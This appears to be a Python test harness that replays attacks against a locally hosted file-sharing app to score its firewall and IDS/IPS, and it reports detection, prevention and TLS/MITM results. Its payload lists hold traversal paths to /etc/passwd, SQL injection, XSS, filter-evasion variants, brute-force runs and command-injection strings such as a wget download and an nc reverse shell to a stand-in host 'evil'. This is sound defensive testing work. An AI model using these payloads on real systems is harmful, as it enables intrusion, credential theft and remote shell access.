"""Attack lab: replays attacks and normal traffic against the secured deployment and scores the perimeter.

    python -m attacks.lab                 # prints tables, writes docs/ATTACK_LAB_RESULTS.md
    python -m attacks.lab --no-write

Every simulated host has its own loopback alias (127.0.x.y), so bans hit only the offender.
The suite is run twice, with the IDS in alert-only mode and in IPS mode, on fresh instances.

Trials (confusion-matrix unit):
  * malicious trial = one attack payload (fresh source IP) or one behavioural campaign (one source IP)
  * benign trial    = one complete legitimate user session (own source IP)
  A trial is FLAGGED if the perimeter dropped any of its requests or the IDS raised any alert for it.
  TP = malicious flagged, FN = malicious not flagged, FP = benign flagged, TN = benign not flagged.
  PREVENTED = at least one request refused by the perimeter AND the payload request never reached the app.
"""
import argparse
import itertools
import json
import logging
import random
import socket
import sys
import tempfile
import threading
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from attacks.client import Client, Resp, tls_context            # noqa: E402
from netsec import pki                                          # noqa: E402
from netsec.firewall import Firewall                            # noqa: E402
from netsec.gateway import Perimeter                            # noqa: E402
from netsec.ids import IDS                                      # noqa: E402
from sdrive import create_app, seed as seedmod                  # noqa: E402
from sdrive.db import connect                                   # noqa: E402

PASSWORDS = {u["username"]: u["password"] for u in seedmod.DEMO_USERS}
_ips = itertools.count(1)
logging.getLogger("werkzeug").setLevel(logging.ERROR)


class FakeClock:
    """IDS clock we can advance, so legitimate sessions are spaced like real users (minutes apart)."""

    def __init__(self):
        self.t = 1_000_000.0

    def __call__(self):
        return self.t

    def advance(self, s):
        self.t += s


def fresh_ip():
    n = next(_ips)
    return f"127.7.{n // 250}.{n % 250 + 1}"


class Lab:
    def __init__(self, mode):
        self.tmp = Path(tempfile.mkdtemp(prefix="sdlab_"))
        self.app = create_app({"PW_SCRYPT_N": 2 ** 10, "KEY_SCRYPT_N": 2 ** 10, "DEMO_MODE": False,
                               "SEED_DEMO": False, "INSTANCE_DIR": self.tmp / "inst",
                               "MASTER_PASSPHRASE": "lab", "COOKIE_SECURE": True})
        c = self.app.extensions["sdrive"]
        db = connect(c.db_path); seedmod.seed(c, db); db.close()
        self.pdir = pki.ensure_pki(self.tmp / "pki")
        self.clock = FakeClock()
        self.per = Perimeter(self.app, tls_port=0, backend_port=0, http_port=0, pki_dir=self.pdir, mode=mode,
                             firewall=Firewall(), ids=IDS(mode=mode, clock=self.clock))
        self.ns = self.per.ns
        self.mode = mode
        self.trials = []          # dicts: scenario, kind(mal|ben), flagged, prevented, first_flag_at, n_req

    def client(self, ip=None, **kw):
        return Client("127.0.0.1", self.per.tls_port, self.pdir / "ca.pem", src=ip or fresh_ip(), **kw)

    def alerts(self):
        return sum(self.ns.ids.counts.values())

    def trial(self, scenario, kind, fn, *, payload_blocks=True):
        """Run fn(client) -> list[Resp]; the client's source IP is fresh. Record outcome."""
        ip = fresh_ip()
        c = self.client(ip)
        a0 = self.alerts()
        resps = fn(c)
        dropped = [i for i, r in enumerate(resps) if r.dropped]
        first_alert_idx = None
        flagged = bool(dropped) or self.alerts() > a0
        first = dropped[0] if dropped else (len(resps) - 1 if flagged else None)
        self.trials.append({"scenario": scenario, "kind": kind, "flagged": flagged,
                            "prevented": bool(dropped) and kind == "mal",
                            "banned": self.ns.firewall.is_blocked(ip), "n_req": len(resps),
                            "first_drop_at": (dropped[0] + 1) if dropped else None, "ip": ip})

    def stop(self):
        self.per.stop()


# ------------------------------------------------------------------------- attack scenarios
TRAVERSAL = ["/api/files/../../etc/passwd/download", "/api/files/..%2f..%2fetc%2fpasswd/download",
             "/api/files/%2e%2e/%2e%2e/etc/passwd/download", "/api/files/%252e%252e%252f%252e%252e%252fetc/passwd/download",
             "/api/folders/1/files?name=....//....//etc/passwd", "/api/files/..\\..\\windows\\system32/download",
             "/api/folders?path=/etc/shadow", "/static/..%2f..%2finstance%2fsdrive.db"]
SQLI = ["' OR '1'='1", "admin' OR 1=1 --", "x' UNION SELECT username,password FROM users--",
        "1; DROP TABLE users", "' or 1=1/*", "x' UNION/**/SELECT null,null--", "1 OR SLEEP(5)", "%27%20OR%201%3D1--"]
XSS = ["<script>alert(1)</script>", "\"><img src=x onerror=alert(1)>", "javascript:alert(document.cookie)",
       "<svg onload=alert(1)>"]
PROBES = ["/.env", "/.git/config", "/wp-login.php", "/phpmyadmin/", "/instance/sdrive.db", "/cgi-bin/test.sh",
          "/server-status", "/actuator/env"]
CMDI = ["x;cat /etc/passwd", "x && wget http://evil/x.sh", "$(whoami)", "x | nc evil 4444 -e /bin/sh"]


def authed(fn):
    """Run an attack as a logged-in student: the firewall's role rules then let the request through,
    so only the IDS signatures (and the app's ACM) stand between the payload and the app."""
    def run(c):
        c.login("student1", PASSWORDS["student1"])
        return fn(c)
    return run


SQLI_EVADE = ["admin'/**/OR/**/1=1#", "x' AND 'a'='a", "'||'1'='1", "1' ORDER BY 3#"]
TRAV_EVADE = ["/api/files/%c0%ae%c0%ae/%c0%ae%c0%ae/secret/download", "/api/files/..;/..;/x/download"]
XSS_EVADE = ["<iframe srcdoc='<p>x</p>'>", "<details open ontoggle=alert(1)>"]


def run_evasion(lab):
    """Attacks the rule set is NOT designed to catch - reported separately and counted in the metrics."""
    t = lab.trial
    for p in SQLI_EVADE:
        t("Evasion: obfuscated SQL injection", "mal", lambda c, p=p: (c.bootstrap(), [c.login(p, "x")])[1])
    for p in TRAV_EVADE:
        t("Evasion: overlong-UTF-8 / ..; traversal", "mal", authed(lambda c, p=p: [c.get(p)]))
    for p in XSS_EVADE:
        t("Evasion: uncommon XSS vectors", "mal", authed(lambda c, p=p: [c.get("/api/folders?q=" + p.replace(" ", "%20"))]))

    def slow_brute(c):
        c.bootstrap()
        out = []
        for i in range(4):                               # 4 guesses, 61 s apart: under every window threshold
            out.append(c.login("ta2", f"Guess{i}!"))
            lab.clock.advance(61)
        return out
    t("Evasion: low-and-slow brute force", "mal", slow_brute)

    def small_scan(c):
        return [c.get(p) for p in ["/a1", "/a2", "/a3", "/a4", "/a5", "/a6", "/a7"]]
    t("Evasion: small scan (7 paths < threshold)", "mal", small_scan)


def run_attacks(lab):
    t = lab.trial
    for p in TRAVERSAL:
        t("Path traversal", "mal", authed(lambda c, p=p: [c.get(p)]))
    for p in SQLI:
        t("SQL injection (login body)", "mal", lambda c, p=p: (c.bootstrap(), [c.login(p, "x")])[1])
    for p in SQLI[:4]:
        t("SQL injection (query string)", "mal", authed(lambda c, p=p: [c.get("/api/folders?q=" + p.replace(" ", "%20"))]))
    for p in XSS:
        t("Script injection (XSS)", "mal", authed(lambda c, p=p: [c.get("/api/folders?q=" + p)]))
    for p in CMDI:
        t("Command injection", "mal", authed(lambda c, p=p: [c.get("/api/folders?x=" + p.replace(" ", "%20"))]))
    for p in PROBES:
        t("Sensitive-file probe", "mal", lambda c, p=p: [c.get(p)])
    for ua in ("sqlmap/1.7.2", "Nikto/2.5", "masscan/1.3", "gobuster/3.6"):
        t("Attack-tool user-agent", "mal", authed(lambda c, ua=ua: [c.get("/api/folders", headers={"User-Agent": ua})]))

    def scan(c):
        paths = ["/admin", "/login.php", "/backup.zip", "/config.json", "/api/v1/users", "/console", "/debug",
                 "/api/admin", "/test", "/old", "/dev", "/upload", "/files", "/db", "/api/internal"]
        return [c.get(p) for p in paths * 2]
    t("Path/port-style scan (campaign)", "mal", scan)

    def brute(c):
        c.bootstrap()
        pw = ["123456", "password", "Faculty123", "faculty1", "letmein", "qwerty", "Faculty@124", "admin", "welcome1",
              "Faculty@1234", "dragon", "iloveyou", "Spring2026", "faculty@123", "root", "toor", "pass1234", "abc123"]
        return [c.login("faculty1", p) for p in pw]
    t("Password brute force (campaign)", "mal", brute)

    def stuffing(c):
        c.bootstrap()
        names = ["admin", "root", "faculty", "teacher", "professor", "ta", "student", "test", "guest", "demo"]
        return [c.login(n, "Welcome@123") for n in names]
    t("Credential stuffing (campaign)", "mal", stuffing)

    def flood(c):
        res, lock = [], threading.Lock()

        def worker():
            w = Client("127.0.0.1", lab.per.tls_port, lab.pdir / "ca.pem", src=c.src)
            for _ in range(30):
                r = w.get("/api/me")
                with lock:
                    res.append(r)
        ths = [threading.Thread(target=worker) for _ in range(10)]
        [x.start() for x in ths]; [x.join() for x in ths]
        return res
    t("Request flood / DoS (campaign)", "mal", flood)

    def mgmt_plane(c):
        c.login("student2", PASSWORDS["student2"])
        out = [c.get("/api/users"), c.get("/api/audit"), c.get("/api/matrix"), c.get("/api/net/status")]
        out.append(c.request("PUT", "/api/matrix", json={"user_id": 4, "object_id": 1, "perms": "rwx"}))
        return out
    t("Student -> management plane", "mal", mgmt_plane)

    def idor(c):
        c.login("student3", PASSWORDS["student3"])
        return [c.get(f"/api/files/{i}/download") for i in range(1, 36)]
    t("IDOR / object-id enumeration (campaign)", "mal", idor)

    def bulk(c):
        c.login("student1", PASSWORDS["student1"])
        return [c.get("/api/files/5/download") for _ in range(24)]
    t("Bulk exfiltration (campaign)", "mal", bulk)

    def smuggle(c):
        return [c.post("/api/login", data=b"0\r\n\r\n", headers={"Transfer-Encoding": "chunked"}),
                c.get("/api/me", headers={"Host": "evil.example"})]
    t("Request smuggling / Host spoofing", "mal", smuggle)

    def verb(c):
        return [c.request("TRACE", "/"), c.request("PATCH", "/api/me"), c.request("CONNECT", "/")]
    t("Dangerous HTTP methods", "mal", verb)


# ------------------------------------------------------------------------- benign traffic
def benign_session(user, rng, mistype):
    def fn(c):
        out = []
        c.bootstrap()
        if mistype:
            out.append(c.login(user, PASSWORDS[user] + "x"))      # honest typo
        out.append(c.login(user, PASSWORDS[user]))
        out.append(c.get("/"))
        out.append(c.get("/static/js/app.js"))
        fl = c.get("/api/folders"); out.append(fl)
        folders = fl.json().get("folders", [])
        for f in rng.sample(folders, k=min(len(folders), 2)):
            lr = c.get(f"/api/folders/{f['id']}/files"); out.append(lr)
            for e in lr.json().get("files", [])[:2]:
                if "r" in e["perms"]:
                    out.append(c.get(f"/api/files/{e['id']}/download"))
                    out.append(c.get(f"/api/files/{e['id']}/preview"))
        if user == "faculty1":
            out += [c.get("/api/matrix"), c.get("/api/users"), c.get("/api/audit?limit=50"), c.get("/api/net/status")]
        out.append(c.post("/api/logout", json={}))
        return out
    return fn


def run_benign(lab, n=36):
    rng = random.Random(7)
    users = list(PASSWORDS)
    lab.clock.advance(3600)
    c = lab.app.extensions["sdrive"]                      # the app's own 300 s account lockout (set by the brute-force
    db = connect(c.db_path)                               # campaign against faculty1) has expired by now
    db.execute("DELETE FROM login_attempts"); db.commit(); db.close()
    for i in range(n):
        u = users[i % len(users)]
        lab.clock.advance(120)           # legitimate sessions are minutes apart on the IDS clock
        lab.trial("Legitimate user session", "ben", benign_session(u, rng, mistype=(i % 5 == 0)))


# ------------------------------------------------------------------------- TLS / MITM checks
class Relay(threading.Thread):
    """Passive on-path attacker: forwards TCP bytes and records what it sees."""

    def __init__(self, target_port):
        super().__init__(daemon=True)
        self.srv = socket.socket(); self.srv.bind(("127.0.0.1", 0)); self.srv.listen(8)
        self.port, self.target, self.seen = self.srv.getsockname()[1], target_port, bytearray()

    def run(self):
        while True:
            try:
                a, _ = self.srv.accept()
            except OSError:
                return
            b = socket.create_connection(("127.0.0.1", self.target))
            for s, d in ((a, b), (b, a)):
                threading.Thread(target=self._pipe, args=(s, d), daemon=True).start()

    def _pipe(self, s, d):
        try:
            while (x := s.recv(4096)):
                self.seen += x
                d.sendall(x)
        except OSError:
            pass
        finally:
            for k in (s, d):
                try: k.shutdown(socket.SHUT_RDWR)
                except OSError: pass

    def stop(self):
        self.srv.close()


def tls_checks():
    out = []
    tmp = Path(tempfile.mkdtemp(prefix="sdtls_"))
    app = create_app({"PW_SCRYPT_N": 2 ** 10, "KEY_SCRYPT_N": 2 ** 10, "DEMO_MODE": False, "SEED_DEMO": False,
                      "INSTANCE_DIR": tmp / "inst", "MASTER_PASSPHRASE": "lab"})
    c = app.extensions["sdrive"]; db = connect(c.db_path); seedmod.seed(c, db); db.close()
    pdir = pki.ensure_pki(tmp / "pki")
    per = Perimeter(app, tls_port=0, backend_port=0, http_port=0, plain_demo=True, pki_dir=pdir)
    secret = "Study@1234"
    try:
        # 1 sniffing: clear text vs TLS
        for label, port, plain in (("Passive sniffing, clear-text HTTP (no TLS)", per.http_port, True),
                                   ("Passive sniffing, HTTPS (TLS)", per.tls_port, False)):
            r = Relay(port); r.start()
            cl = Client("127.0.0.1", r.port, pdir / "ca.pem", src="127.0.0.9", plain=plain,
                        ctx=None if plain else tls_context(pdir / "ca.pem"))
            if not plain:
                cl.host = "localhost"
            cl.bootstrap(); cl.login("student1", secret); time.sleep(0.2)
            leaked = secret.encode() in bytes(r.seen) or b"student1" in bytes(r.seen)
            out.append((label, "password and username visible on the wire" if leaked else
                        "only ciphertext observed (password/username/cookie not visible)", leaked))
            r.stop()
        # 2 MITM with rogue CA
        rogue = pki.ensure_pki(tmp / "rogue")
        rr = Client("127.0.0.1", per.tls_port, rogue / "ca.pem", src="127.0.0.10").get("/api/me")
        out.append(("Active MITM: certificate signed by attacker's CA", "client aborts: " + (rr.error or "")[:70],
                    rr.status != 0))
        # 3 wrong host name
        ctx = tls_context(pdir / "ca.pem")
        try:
            with socket.create_connection(("127.0.0.1", per.tls_port)) as s:
                ctx.wrap_socket(s, server_hostname="evil.example")
            out.append(("Server impersonation (hostname mismatch)", "accepted", True))
        except Exception as e:
            out.append(("Server impersonation (hostname mismatch)", "client aborts: " + type(e).__name__, False))
        # 4 downgrade
        import ssl
        res = "n/a"
        for ver in ("TLSv1", "TLSv1_1"):
            try:
                cx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT); cx.check_hostname = False; cx.verify_mode = ssl.CERT_NONE
                cx.set_ciphers("ALL:@SECLEVEL=0")
                v = getattr(ssl.TLSVersion, ver)
                cx.minimum_version = cx.maximum_version = v
                with socket.create_connection(("127.0.0.1", per.tls_port), source_address=("127.0.0.11", 0)) as s:
                    cx.wrap_socket(s, server_hostname="localhost")
                res = f"{ver} ACCEPTED"; break
            except (ssl.SSLError, ValueError, OSError) as e:
                res = f"{ver.replace('_', '.')} handshake refused ({type(e).__name__})"
        out.append(("Protocol downgrade to TLS 1.0/1.1", res, "ACCEPTED" in res))
        # 5 plain HTTP to the redirect/clear-text port is a demo-only port
        # 6 negotiated parameters
        cx = tls_context(pdir / "ca.pem")
        with socket.create_connection(("127.0.0.1", per.tls_port)) as s:
            with cx.wrap_socket(s, server_hostname="localhost") as t:
                out.append(("Negotiated session", f"{t.version()}, {t.cipher()[0]}, {t.cipher()[2]}-bit key", False))
    finally:
        per.stop()
    return out


# ------------------------------------------------------------------------- scoring
def score(trials):
    mal = [t for t in trials if t["kind"] == "mal"]
    ben = [t for t in trials if t["kind"] == "ben"]
    tp = sum(t["flagged"] for t in mal); fn = len(mal) - tp
    fp = sum(t["flagged"] for t in ben); tn = len(ben) - fp
    prev = sum(t["prevented"] for t in mal)
    n = len(trials)
    return {"malicious": len(mal), "benign": len(ben), "TP": tp, "FN": fn, "FP": fp, "TN": tn,
            "detection_rate": tp / len(mal), "prevention_rate": prev / len(mal),
            "false_positive_rate": fp / len(ben) if ben else 0.0, "precision": tp / (tp + fp) if tp + fp else 1.0,
            "accuracy": (tp + tn) / n}


def per_scenario(trials):
    rows = {}
    for t in trials:
        r = rows.setdefault(t["scenario"], {"kind": t["kind"], "n": 0, "flagged": 0, "prevented": 0, "banned": 0, "lead": []})
        r["n"] += 1; r["flagged"] += t["flagged"]; r["prevented"] += t["prevented"]; r["banned"] += t["banned"]
        if t["first_drop_at"]:
            r["lead"].append(t["first_drop_at"] - 1)
    return rows


def pct(x):
    return f"{100 * x:.1f}%"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--no-write", action="store_true")
    a = ap.parse_args()
    results = {}
    for mode in ("ids", "ips"):
        lab = Lab(mode)
        try:
            run_attacks(lab); run_evasion(lab); run_benign(lab)
        finally:
            lab.stop()
        results[mode] = {"score": score(lab.trials), "rows": per_scenario(lab.trials),
                         "alerts": dict(lab.ns.ids.counts), "fw": lab.ns.firewall.snapshot()["stats"]}
    tls = tls_checks()

    lines = ["# Attack Lab Results", "",
             "Generated by `python -m attacks.lab` against a fresh instance per mode (TLS gateway + firewall + IDS/IPS in front of the app).",
             "A *trial* is one attack payload / campaign (malicious) or one full legitimate user session (benign); a trial is *flagged* when the perimeter dropped a request or the IDS raised an alert for it.", "",
             "## 1. Overall metrics", "",
             "| Metric | IDS mode (alert only) | IPS mode (alert + block) |", "|---|---|---|"]
    si, sp = results["ids"]["score"], results["ips"]["score"]
    for k, lab_ in (("malicious", "Malicious trials"), ("benign", "Benign sessions"), ("TP", "True positives"),
                    ("FN", "False negatives"), ("FP", "False positives"), ("TN", "True negatives")):
        lines.append(f"| {lab_} | {si[k]} | {sp[k]} |")
    for k, lab_ in (("detection_rate", "Detection rate (recall)"), ("prevention_rate", "Prevention rate (attack stopped at perimeter)"),
                    ("false_positive_rate", "False-positive rate"), ("precision", "Precision"), ("accuracy", "Accuracy")):
        lines.append(f"| {lab_} | {pct(si[k])} | {pct(sp[k])} |")
    lines += ["", "## 2. Per-scenario results (IPS mode)", "",
              "| Scenario | Trials | Detected | Prevented | Source banned | Requests that got through before first drop |", "|---|---|---|---|---|---|"]
    for name, r in results["ips"]["rows"].items():
        lead = (f"{sum(r['lead']) / len(r['lead']):.1f} avg" if r["lead"] else "n/a")
        lines.append(f"| {name} | {r['n']} | {r['flagged']}/{r['n']} | {r['prevented']}/{r['n']} | {r['banned']}/{r['n']} | {lead if r['kind'] == 'mal' else '-'} |")
    lines += ["", "Same scenarios in IDS mode (detected / prevented):", "", "| Scenario | Detected | Prevented |", "|---|---|---|"]
    for name, r in results["ids"]["rows"].items():
        lines.append(f"| {name} | {r['flagged']}/{r['n']} | {r['prevented']}/{r['n']} |")
    lines += ["", "## 3. Alerts raised by rule (IPS run)", "", "| Rule | Count |", "|---|---|"]
    for k, v in sorted(results["ips"]["alerts"].items()):
        lines.append(f"| {k} | {v} |")
    lines += ["", "Firewall counters (IPS run): " + json.dumps(results["ips"]["fw"]), "",
              "## 4. TLS / man-in-the-middle checks", "", "| Attack | Observed outcome | Attack succeeded? |", "|---|---|---|"]
    for name, outcome, ok in tls:
        succ = "YES" if ok else "no"
        if name.startswith("Negotiated"):
            succ = "-"
        lines.append(f"| {name} | {outcome} | {succ} |")
    text = "\n".join(lines) + "\n"
    print(text)
    if not a.no_write:
        (ROOT / "docs").mkdir(exist_ok=True)
        (ROOT / "docs" / "ATTACK_LAB_RESULTS.md").write_text(text)
        (ROOT / "docs" / "attack_lab_results.json").write_text(json.dumps(
            {m: {"score": results[m]["score"], "alerts": results[m]["alerts"]} for m in results}, indent=1))


if __name__ == "__main__":
    main()
